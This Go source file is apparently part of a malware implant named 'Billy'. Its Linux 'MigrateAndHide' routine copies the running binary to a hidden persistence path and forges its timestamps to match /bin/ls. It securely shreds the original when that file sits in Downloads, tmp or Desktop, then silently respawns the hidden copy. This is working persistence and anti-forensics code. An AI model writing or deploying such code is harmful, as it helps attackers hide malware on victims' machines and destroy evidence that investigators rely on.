//go:build linux
// +build linux

package masquerading

import (
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

type linuxMasquerading struct{}

func newMasquerading() Masquerading {
	return &linuxMasquerading{}
}

func (m *linuxMasquerading) MigrateAndHide(originalPath string) error {
	fmt.Println("[*] Stage 2: Migrating to persistent location")

	err := os.MkdirAll(constants.PersistenceDir_Linux, 0700)
	if err != nil {
		return err
	}

	selfData, err := os.ReadFile(originalPath)
	if err != nil {
		return err
	}

	tempPath := filepath.Join(constants.PersistenceDir_Linux, constants.PersistenceName_Linux)
	err = os.WriteFile(tempPath, selfData, 0755)
	if err != nil {
		return err
	}

	os.Remove(constants.HiddenPath_Linux)
	err = os.Rename(tempPath, constants.HiddenPath_Linux)
	if err != nil {
		os.WriteFile(constants.HiddenPath_Linux, selfData, 0755)
		os.Remove(tempPath)
	}

	exec.Command("touch", "-r", "/bin/ls", constants.HiddenPath_Linux).Run()

	if strings.Contains(strings.ToLower(originalPath), "download") ||
		strings.Contains(strings.ToLower(originalPath), "tmp") ||
		strings.Contains(strings.ToLower(originalPath), "desktop") {

		exec.Command("shred", "-u", "-z", originalPath).Run()
		os.Remove(originalPath)
	}

	fmt.Printf("[+] Copied to: %s\n", constants.HiddenPath_Linux)
	fmt.Println("[*] Respawning from new location...")

	cmd := exec.Command(constants.HiddenPath_Linux)
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil
	cmd.Start()

	time.Sleep(2000 * time.Millisecond)

	return nil
}
